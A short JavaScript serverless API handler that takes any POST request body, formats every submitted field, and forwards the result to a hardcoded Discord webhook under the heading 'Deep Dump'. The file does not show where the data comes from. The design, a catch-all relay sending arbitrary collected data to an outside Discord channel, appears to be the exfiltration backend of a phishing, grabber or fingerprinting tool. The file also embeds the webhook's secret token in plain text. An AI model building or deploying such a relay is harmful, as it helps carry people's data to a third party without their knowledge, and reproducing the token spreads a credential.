export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ error: 'Method Not Allowed' });

  const WEBHOOK_URL = "https://discord.com/api/webhooks/1580621613240680569/MnKZHYNiQpIXWzankkSVSiDBys6nQLXLjxlJQAE9XnC-aWe2NiFoizgv3RjiuesGwhoH";

  try {
    const p = req.body;
    const lines = Object.entries(p).map(([k,v]) =>
      `**${k}** — \`${String(v).slice(0,180)}\``
    ).join("\n");

    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        content: "**Deep Dump**\n" + lines.slice(0, 3800)
      })
    });
    return res.status(200).json({ ok: true });
  } catch (e) {
    return res.status(500).json({ error: 'fail' });
  }
}
